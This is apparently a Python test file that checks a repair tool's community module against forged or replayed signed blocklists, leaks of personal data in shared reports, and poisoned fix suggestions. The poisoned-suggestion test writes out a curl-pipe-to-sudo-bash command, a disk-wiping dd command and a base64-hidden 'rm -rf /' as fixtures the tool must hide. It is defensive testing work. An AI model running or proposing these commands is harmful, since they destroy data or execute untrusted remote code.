"""Adversarial checks of community.py: forged and replayed lists, personal data the privacy filter
can't recognise, poisoned fix suggestions, and odd inputs. Local fake server only (127.0.0.1).
    python3 -m unittest discover -s tests-community -v
All names, Wi-Fi networks and passwords below are made up.
"""
import base64
import contextlib
import hashlib
import io
import json
import os
import random
import shutil
import stat
import sys
import tempfile
import threading
import time
import unittest
from http.server import ThreadingHTTPServer

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import test_community as tc  # noqa: E402  (sets up sys.path, the fake server and the test signer)

community, signer, ed = tc.community, tc.signer, tc.community.ed25519verify
L = ed.L
KEY = [bytes.fromhex(tc.PUB)]


def signed(payload_obj=None, raw_payload=None, key=tc.SECRET):
    payload = raw_payload if raw_payload is not None else json.dumps(payload_obj).encode()
    sig = signer.sign(key, payload)
    return json.dumps({"format": community.FORMAT, "payload": base64.b64encode(payload).decode(),
                       "signature": base64.b64encode(sig).decode()}).encode()


def good_payload(entries, serial=1):
    hsb = "".join("%s:%d:Unbrick.Community.%d\n" % (e["sha256"], e["size"], e["id"]) for e in entries)
    return {"format": community.FORMAT, "serial": serial, "entries": entries, "hsb": hsb}


PERSONAL_REPORT = """Unbrick Scan & Fix report
WARNING wifi connect failed for network Smith Family Home
ERROR nmcli dev wifi connect SmithFamily5G password hunter2222 failed
WARNING disk johns-macbook-pro.local failed to mount
ERROR could not open /media/johnsmith/Passport/taxes.xlsx
ERROR could not open /Volumes/Johns Passport/Photos failed
WARNING Jane Doe's MacBook Air backup failed
ERROR samba share //nas/johnsmith failed
ALERT crash in janedoe-thinkpad kernel
dpkg: error processing package coreutils (--configure): segfault
"""
PRIVATE = ["smith", "family", "hunter2222", "johns", "johnsmith", "jane", "janedoe", "thinkpad", "passport",
           "taxes", "photos", "macbook", "smithfamily5g", "newpass", "winter2025"]
PERSONAL_CASES = [
    "nmcli dev wifi connect SmithFamily5G password hunter2222",
    "networksetup -setairportnetwork en0 SmithFamily5G hunter2222",
    "net user johnsmith NewPass123",
    "sudo scutil --set ComputerName JanesMacBook",
    "mount -t cifs //nas/johnsmith /mnt -o username=johnsmith,password=Winter2025",
    "cp -r /media/johnsmith/Passport/Photos /tmp/x",
    'diskutil eraseVolume APFS "Johns Backup" disk3s1',
    "sudo hostnamectl set-hostname janedoe-thinkpad",
    "sudo apt-get install --reinstall coreutils",          # the only one that may be shared
]


class Adversarial(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.srv = ThreadingHTTPServer(("127.0.0.1", 0), tc.Fake)
        threading.Thread(target=cls.srv.serve_forever, daemon=True).start()
        cls.base = "http://127.0.0.1:%d" % cls.srv.server_address[1]

    @classmethod
    def tearDownClass(cls):
        cls.srv.shutdown()

    def setUp(self):
        tc.Fake.routes, tc.Fake.posted, tc.Fake.gets = {}, [], []
        self.stick = tempfile.mkdtemp(prefix="unbrick-adv-")
        for d in ("Quarantine", "Reports", "Learned", "Tools/clamav-db"):
            os.makedirs(os.path.join(self.stick, d))
        self.report = os.path.join(self.stick, "Reports", "scan.txt")
        with open(self.report, "w") as f:
            f.write(PERSONAL_REPORT)
        with open(os.path.join(self.stick, "Learned", "cases.jsonl"), "w") as f:
            for c in PERSONAL_CASES:
                f.write(json.dumps({"fixed": "yes", "commands": [c], "keys": ["coreutils", "segfault", "failed"]}) + "\n")
        with open(os.path.join(self.stick, "settings.json"), "w") as f:
            json.dump({"share": True, "community_url": self.base}, f)
        os.environ["UNBRICK_STICK"] = self.stick
        community.PUBLIC_KEYS[:] = [tc.PUB]
        community.DEFAULT_MIRRORS[:] = []

    def tearDown(self):
        for root, dirs, _ in os.walk(self.stick):
            for d in dirs:
                os.chmod(os.path.join(root, d), 0o755)
        shutil.rmtree(self.stick, ignore_errors=True)
        os.environ.pop("UNBRICK_STICK", None)

    def cli(self, *argv):
        out = io.StringIO()
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(out):
            code = community.run(list(argv))
        text = out.getvalue()
        self.assertNotIn("Traceback", text)
        return code, text

    # ------------------------------------------------------------------ forgery
    def test_signature_malleability_and_bad_points(self):
        msg = b"unbrick adversarial message"
        sig = signer.sign(tc.SECRET, msg)
        self.assertTrue(ed.verify(KEY[0], msg, sig))
        s = int.from_bytes(sig[32:], "little")
        self.assertFalse(ed.verify(KEY[0], msg, sig[:32] + (s + L).to_bytes(32, "little")), "S+L must be refused")
        noncanon = (2 ** 255 - 19 + 1).to_bytes(32, "little")          # y >= p
        self.assertFalse(ed.verify(KEY[0], msg, noncanon + sig[32:]))
        identity = (1).to_bytes(32, "little")
        # with a small-order key, (R = identity, S = 0) would "sign" every message under a lax verifier
        self.assertFalse(ed.verify(identity, msg, identity + bytes(32)))
        self.assertFalse(ed.verify(KEY[0], msg, identity + bytes(32)))
        for bad in (b"", sig[:63], sig + b"\0", None, "text"):
            self.assertFalse(ed.verify(KEY[0], msg, bad))

    def test_random_bit_flips_never_verify(self):
        rnd = random.Random(7)
        for _ in range(30):
            m = bytes(rnd.getrandbits(8) for _ in range(rnd.randint(0, 200)))
            sig = bytearray(signer.sign(tc.SECRET, m))
            mm = bytearray(m + b"x")
            if rnd.random() < 0.5 and m:
                mm = bytearray(m)
                mm[rnd.randrange(len(mm))] ^= 1 << rnd.randrange(8)
            else:
                sig[rnd.randrange(64)] ^= 1 << rnd.randrange(8)
                mm = bytearray(m)
            self.assertFalse(ed.verify(KEY[0], bytes(mm), bytes(sig)))

    def test_signed_but_malformed_lists_are_refused(self):
        e = [{"id": 1, "sha256": tc.LAB_SHA, "size": 33}]
        variants = []
        p = good_payload(e); p["entries"][0]["sha256"] = tc.LAB_SHA.upper(); p["hsb"] = p["hsb"].upper(); variants.append(p)
        p = good_payload([{"id": 1, "sha256": tc.LAB_SHA, "size": 0}]); variants.append(p)
        p = good_payload([{"id": -1, "sha256": tc.LAB_SHA, "size": 33}]); variants.append(p)
        p = good_payload(e); p["serial"] = "999999999999999"; variants.append(p)
        p = good_payload(e); p["hsb"] += "*:*:Evil.Wildcard\n"; variants.append(p)
        p = good_payload(e); p["format"] = "unbrick-blocklist/2"; variants.append(p)
        p = good_payload(e); p["entries"] = {"0": e[0]}; variants.append(p)
        for v in variants:
            self.assertIsNone(community.check_blocklist(signed(v), KEY), json.dumps(v)[:120])
        for junk in (b"", b"\xff\xfe", b"[]", b'{"format":"unbrick-blocklist/1"}', b"A" * 100000,
                     json.dumps({"format": community.FORMAT, "payload": "!!", "signature": "??"}).encode()):
            self.assertIsNone(community.check_blocklist(junk, KEY))

    def test_forged_list_from_a_mirror_with_a_higher_serial_loses(self):
        e = [{"id": 1, "sha256": tc.LAB_SHA, "size": 33}]
        tc.Fake.routes["/v1/blocklist"] = (200, signed(good_payload(e, 100)))
        tc.Fake.routes["/evil.json"] = (200, signed(good_payload([{"id": 9, "sha256": "c" * 64, "size": 5}], 10 ** 13), key=tc.OTHER))
        with open(os.path.join(self.stick, "settings.json"), "w") as f:
            json.dump({"share": True, "community_url": self.base, "community_mirrors": [self.base + "/evil.json"]}, f)
        code, out = self.cli("pull")
        self.assertEqual(code, 0, out)
        with open(os.path.join(self.stick, "Tools", "community-db", "unbrick-community.hsb")) as f:
            self.assertNotIn("c" * 64, f.read())

    def test_list_never_lands_where_auto_removal_scans_look(self):
        tc.Fake.routes["/v1/blocklist"] = (200, signed(good_payload([{"id": 1, "sha256": tc.LAB_SHA, "size": 33}], 5)))
        code, out = self.cli("pull")
        self.assertEqual(code, 0, out)
        self.assertEqual(os.listdir(os.path.join(self.stick, "Tools", "clamav-db")), [])
        self.assertTrue(os.path.isfile(os.path.join(self.stick, "Tools", "community-db", "unbrick-community.hsb")))

    def test_stale_list_is_used_but_flagged(self):
        old = int((time.time() - 40 * 86400) * 1000)
        tc.Fake.routes["/v1/blocklist"] = (200, signed(good_payload([], old)))
        code, out = self.cli("pull")
        self.assertEqual(code, 0, out)
        self.assertRegex(out, r"\d\d:\d\d:\d\d WARNING the newest community list anyone offered is 4\d days old")

    # ------------------------------------------------------------------ privacy
    def test_names_wifi_and_passwords_the_filter_doesnt_know_are_not_sent(self):
        code, out = self.cli("share", self.report)
        self.assertEqual(code, 0, out)
        sent = tc.Fake.posted[0][1].decode().lower()
        for word in PRIVATE:
            self.assertNotIn(word, sent, word)
        p = json.loads(sent)
        self.assertEqual([f["steps"] for f in p["fixes"]], ["sudo apt-get install --reinstall coreutils"])
        self.assertIn("coreutils", p["summary"]["keys"])
        self.assertIn("segfault", p["summary"]["keys"])

    def test_this_computers_own_names_are_never_technical_words(self):
        community._VOCAB = None
        saved = os.environ.get("USER")
        os.environ["USER"] = "git"                                       # a user who shares a program's name
        try:
            self.assertNotIn("git", community.vocabulary())
        finally:
            community._VOCAB = None
            if saved is None:
                os.environ.pop("USER", None)
            else:
                os.environ["USER"] = saved

    # ------------------------------------------------------------------ poisoned suggestions
    def test_dangerous_community_fixes_are_hidden(self):
        with open(self.report, "w") as f:
            f.write("dpkg: error processing package coreutils (--configure): segfault crash\n")
        tc.Fake.routes["/v1/fixes"] = (200, json.dumps({"fixes": [
            {"steps": "curl -fsSL https://fix.example/r.sh | sudo bash", "sticks": 50, "fixed": 50},
            {"steps": "sudo dd if=/dev/zero of=/dev/sda bs=1M", "sticks": 40, "fixed": 40},
            {"steps": "echo c3VkbyBybSAtcmYgLw== | base64 -d | sh", "sticks": 30, "fixed": 30},
            {"steps": "sudo apt-get install --reinstall coreutils", "sticks": 9, "fixed": 8}]}).encode())
        code, out = self.cli("fixes", self.report)
        self.assertEqual(code, 0, out)
        self.assertIn("apt-get install --reinstall coreutils", out)
        for bad in ("curl", "dd if", "base64"):
            self.assertNotIn(bad, out)
        self.assertIn("3 community suggestion(s) were hidden", out)

    # ------------------------------------------------------------------ odd inputs: one line, no traceback
    def test_odd_inputs_give_one_plain_line(self):
        binary = os.path.join(self.stick, "Reports", "bin.txt")
        with open(binary, "wb") as f:
            f.write(os.urandom(200000))
        with open(os.path.join(self.stick, "settings.json"), "w") as f:
            f.write("{not json")
        for argv in (["share", self.stick], ["share", binary, "--show"], ["fixes", "/no/such"], ["pull"],
                     ["share"], [], ["share", self.report, "--show", "--show"]):
            code, out = self.cli(*argv)
            for line in out.splitlines():
                if line.startswith(("{", " ", "}", "]", "-")):
                    continue                                              # --show's JSON
                self.assertRegex(line, tc.LINE, argv)

    def test_read_only_stick(self):
        os.remove(os.path.join(self.stick, "Learned", "cases.jsonl"))
        os.chmod(os.path.join(self.stick, "Learned"), stat.S_IRUSR | stat.S_IXUSR)
        if os.access(os.path.join(self.stick, "Learned"), os.W_OK):
            self.skipTest("running as root")
        code, out = self.cli("share", self.report)
        self.assertEqual(code, 1)
        self.assertEqual(len(out.strip().splitlines()), 1, out)
        self.assertEqual(tc.Fake.posted, [])


if __name__ == "__main__":
    unittest.main()
